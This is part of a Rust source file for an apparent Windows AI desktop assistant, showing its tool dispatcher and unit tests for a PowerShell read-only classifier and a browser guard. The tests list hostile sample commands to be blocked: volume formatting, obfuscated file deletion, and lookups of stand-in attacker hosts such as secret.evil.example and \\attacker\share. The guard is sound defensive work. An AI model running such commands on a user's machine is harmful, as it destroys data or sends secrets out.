            crate::open_settings(crate::moon::app().ok_or("no app")?, Some("links".into()))?;
            Ok(t("Ayarlar ▸ Bağlantılar açıldı; kullanıcı orada bir hizmet bağlayabilir ya da skill ekleyebilir.", "Settings ▸ Connections is open; the user can link a service or add a skill there."))
        }
        "use_skill" => crate::skills::read(s(a, "name")),
        "ask_agent" => {
            let agent = s(a, "agent");
            if !crate::acp::installed().iter().any(|x| x.id == agent) {
                return Err(t(&format!("{agent} bu bilgisayarda kurulu değil."), &format!("{agent} is not installed on this PC.")));
            }
            let app = crate::moon::app().ok_or("no app")?;
            let acp = app.try_state::<Arc<crate::acp::Acp>>().ok_or("no agents")?.inner().clone();
            let who = agent_name(agent);
            let said = tauri::async_runtime::block_on(acp.ask(agent, s(a, "task"))).map_err(|e| {
                t(&format!("{who} işi bitiremedi ({e}). Kullanıcıya {who}’ın cevap veremediğini söyle; cevabı kendin verirsen bunun senin cevabın olduğunu belirt."), &format!("{who} could not finish ({e}). Tell the user {who} gave no answer; if you answer yourself, say it is your own answer."))
            })?;
            Ok(if said.is_empty() { t("(Ajan bir şey söylemeden bitirdi.)", "(The agent finished without saying anything.)") } else { said })
        }
        "wait_for_user" => crate::moon::wait_for(call_id, s(a, "what"), s(a, "done_when")),
        _ => Err(with_list(t(&format!("{name} diye bir araç yok."), &format!("There is no tool called {name}.")), t("Şunlardan biri olabilir", "It may be one of"), &crate::fixes::nearest(&name.replace(['_', '-', '.'], " "), tool_names(), 5))),
    }
}

pub(crate) fn agent_name(id: &str) -> String {
    crate::acp::available().into_iter().find(|a| a.id == id).map(|a| a.name).unwrap_or_else(|| id.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn text_added_to_a_file_keeps_its_encoding_and_line_endings() {
        use crate::text::{decode, encode, Stored};
        let dir = std::env::temp_dir().join(format!("fm-append-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        // a list Notepad saved as "Unicode"
        let f = dir.join("liste.txt");
        std::fs::write(&f, encode("alışveriş\r\n", Stored::Utf16 { be: false }, true)).unwrap();
        run("t", "write_text", &json!({"path": f.to_string_lossy(), "content": "süt\nekmek", "append": true})).unwrap();
        assert_eq!(decode(&std::fs::read(&f).unwrap(), None), "alışveriş\r\nsüt\r\nekmek");
        // a new file is plain UTF-8
        let g = dir.join("yeni.txt");
        run("t", "write_text", &json!({"path": g.to_string_lossy(), "content": "çay", "append": true})).unwrap();
        assert_eq!(std::fs::read(&g).unwrap(), "çay".as_bytes());
        let _ = std::fs::remove_dir_all(&dir);
    }
    #[test]
    fn gives_arguments_their_declared_types() {
        let a = typed_args("start_game", json!({"name": "Fortnite", "wait": "false", "minutes": "10"}));
        assert_eq!(a, json!({"name": "Fortnite", "wait": false, "minutes": 10}));
        let b = typed_args("find_files", json!({"query": 1984, "limit": "5"}));
        assert_eq!(b, json!({"query": "1984", "limit": 5}));
        assert_eq!(typed("integer", json!("lots")), json!("lots"));
    }
    #[test]
    fn expands_variables_once() {
        std::env::set_var("FM_TEST_PCT", "a%b%");
        assert_eq!(expand_env(r"x\%FM_TEST_PCT%\y"), r"x\a%b%\y");
        assert_eq!(expand_env("50%_to_100%.txt"), "50%_to_100%.txt");
        assert_eq!(expand_env("%FM_TEST_UNSET_X%"), "%FM_TEST_UNSET_X%");
        assert_eq!(expand_env("100%"), "100%");
    }
    #[test]
    fn encodes_queries() {
        assert_eq!(enc("kedi video"), "kedi+video");
        assert_eq!(enc("ç&?"), "%C3%A7%26%3F");
    }
    #[test]
    fn read_only_powershell_runs_without_asking() {
        for ok in [
            "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5 Name, CPU",
            "Get-ChildItem \"$env:USERPROFILE\\Desktop\" -Recurse -Filter *.pdf | Measure-Object",
            "$p = Get-Process spotify -ErrorAction SilentlyContinue; if ($p) { $p.Count } else { 'none' }",
            "Test-Path C:\\Windows; Get-Service | Where-Object { $_.Status -eq 'Running' } | Format-Table -AutoSize | Out-String",
            "(Get-ChildItem C:\\Users).Count",
        ] {
            assert!(ps_read_only(ok), "{ok}");
        }
        for no in [
            "Stop-Process -Name spotify",
            "Get-Process notepad | Stop-Process",
            "Get-Process notepad | ForEach-Object Kill",
            "Get-Process notepad | % { $_.Kill() }",
            "(Get-Item a.txt).Delete()",
            "(Get-Item a.txt).IsReadOnly = $true",
            "Get-Content a.txt > b.txt",
            "Get-ChildItem | ForEach-Object { Remove-Item $_ }",
            "gci | % { ri $_ }",
            "& 'C:\\x.exe'",
            "taskkill /IM chrome.exe",
            ".\\script.ps1",
            "./script.ps1",
            "../../Windows/System32/cmd.exe /c del x",
            "..\\x.bat",
            "Get-ChildItem -Name x Remove-Item",
            "[System.IO.File]::Delete('a')",
            "Get-Content a.txt | Out-File b.txt",
            "Get-Item 'C:\\a.txt' | % ('Delete')",
            "Get-Process | ForEach-Object ('Kill')",
            "Get-Process | foreach Kill",
            "$m='Delete'; (Get-Item a.txt).$m()",
            "(Get-Item a.txt).'Delete'()",
            "(Get-Item a.txt).(\"Del\"+\"ete\")()",
            "$env:PATH = 'C:\\evil'",
            "$global:PSDefaultParameterValues = @{}",
            "Resolve-DnsName secret.evil.example",
            "Test-NetConnection evil.example -Port 80",
            "Test-Connection evil.example",
            "Get-Content \\\\attacker\\share\\x",
            "Get-Process -ComputerName attacker",
            "Get-Help Get-Item -Online",
            "Format-Volume -DriveLetter D",
            "foreach ($x in clc a.txt) { $x }",
            "foreach ($x in Clear-Content a.txt) { $x }",
            "Select-Object -First 1 | Format-Volume",
            "Get-Content ([char]92)",
        ] {
            assert!(!ps_read_only(no), "{no}");
        }
        assert!(ps_read_only("foreach ($p in Get-Process) { $p.Name }"));
        assert!(ps_read_only("Resolve-Path ~\\Desktop; Test-Path C:\\x"));
    }

    #[test]
    fn powershell_itself_is_asked_what_a_script_runs() {
        for ok in ["Get-Process | Sort-Object CPU -Descending | Select-Object -First 5 Name, CPU", "$p = Get-Process x -ErrorAction SilentlyContinue; if ($p) { $p.Count } else { 'none' }", "gci $env:USERPROFILE | ? { $_.Length -gt 10 } | ft Name"] {
            assert!(ps_reader_agrees(ok), "{ok}");
        }
        for no in ["Format-Volume -DriveLetter D", "foreach ($x in clc a.txt) { $x }", "Get-Process -Comp evil", "${c:\\a.txt} = ''", "gc a.txt > b.txt", "& 'x.exe'", "if (", "gc ('\\' + '\\evil\\x')", "Get-Process | Clear–Content"] {
            assert!(!ps_reader_agrees(no), "{no}");
        }
    }

    #[test]
    fn only_what_is_just_looked_at_opens_without_asking() {
        for ok in ["C:\\a\\rapor.pdf", "C:\\a\\B.JPG", "C:\\a\\x.docx", "C:\\Windows"] {
            assert!(only_shown(Path::new(ok)), "{ok}");
        }
        for no in ["C:\\a\\x.py", "C:\\a\\x.ahk", "C:\\a\\x.msc", "C:\\a\\x.iso", "C:\\a\\x.docm", "C:\\a\\x.pdf.exe", "C:\\a\\x.exe.", "C:\\a\\x", "C:\\a\\x.newkind"] {
            assert!(!only_shown(Path::new(no)), "{no}");
        }
        for yes in ["C:\\a\\x.py", "C:\\a\\x.exe. ", "C:\\a\\x.txt:y", "C:\\a\\x.docm"] {
            assert!(executable(Path::new(yes)), "{yes}");
        }
        assert!(!executable(Path::new("C:\\a\\x.txt")));
    }

    #[test]
    fn spots_scripts_that_print_what_files_say() {
        for yes in ["gc\ta.txt", "gc'a.txt'", "Get-Content a.txt", "type notes.md", "Get-Clipboard", "Import-Csv x.csv"] {
            assert!(ps_reads_text(yes), "{yes}");
        }
        for no in ["Get-Process | Select Name", "Get-ChildItem C:\\Users", "Get-Service | Where-Object Status -eq Running"] {
            assert!(!ps_reads_text(no), "{no}");
        }
    }

    #[test]
    fn schema_is_valid() {
        let s = schema();
        let list = s.as_array().unwrap();
        assert!(list.len() > 20);
        for f in list {
            let name = f["function"]["name"].as_str().unwrap();
            assert!(!describe(name, &json!({})).0.is_empty());
        }
    }

    #[test]
    fn looking_something_up_never_opens_the_browser() {
        let s = schema();
        let names: Vec<&str> = s.as_array().unwrap().iter().filter_map(|f| f["function"]["name"].as_str()).collect();
        // the search that reads results itself, and the browser's tool under a name that says so
        assert!(names.contains(&"search_web") && names.contains(&"read_page") && names.contains(&"open_search_page"));
        assert!(!names.contains(&"web_search"), "a name a model takes for a search must not open the browser");
        // a model that still calls the old name is told it searched, not that a browser opened
        assert_eq!(describe("web_search", &json!({"query": "x"})), describe("search_web", &json!({"query": "x"})));
    }

    #[test]
    fn the_browser_opens_only_when_the_user_asks_for_it() {
        let _l = crate::guard::TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        crate::guard::new_turn();
        crate::guard::asked("dolar bugün kaç TL");
        // a question: the browser is neither opened nor brought up, and the card says what happens
        assert!(matches!(without_browser("t", "open_app", &json!({"name": "Chrome"})), Some(Err(_))));
        assert!(matches!(without_browser("t", "focus_app", &json!({"name": "msedge.exe"})), Some(Err(_))));
        assert!(without_browser("t", "open_app", &json!({"name": "notepad"})).is_none(), "other apps open as before");
        let browser = |l: String| l.contains("browser") || l.contains("Tarayıcı");
        assert!(!browser(describe("open_search_page", &json!({"query": "dolar"})).0));
        let read = describe("open_url", &json!({"url": "x.com"})).0;
        assert!(read.starts_with("Reading") || read.starts_with("Okunuyor"), "{read}");
        // asked for: everything runs as the model called it
        crate::guard::new_turn();
        crate::guard::asked("Chrome'u aç ve dolar kurunu göster");
        for (name, a) in [("open_app", json!({"name": "Chrome"})), ("open_search_page", json!({"query": "dolar"})), ("open_url", json!({"url": "x.com"})), ("youtube_play", json!({"query": "x"}))] {
            assert!(without_browser("t", name, &a).is_none(), "{name}");
        }
        assert!(browser(describe("open_search_page", &json!({"query": "dolar"})).0));
        crate::guard::new_turn();
    }
    #[test]
    fn reads_the_text_of_a_page() {
        let html = "<html><HEAD><title>T</title><style>p{}</style></head><body><header>Menü</header><nav><a>skip</a></nav><SCRIPT>var x='<p>';</SCRIPT><h1>Başlık</h1><p>Bir &amp; iki&nbsp;&#252;&#x00e7;</p><ul><li>a</li><li>b</li></ul><footer>f</footer></body></html>";
        assert_eq!(page_text(html), "Menü
Başlık
Bir & iki üç
a
b");
        assert_eq!(host_of("https://www.example.com/a?b"), "example.com");
        assert_eq!(decode_entities("&bogus; & &lt;b&gt;"), "&bogus; & <b>");
    }
}
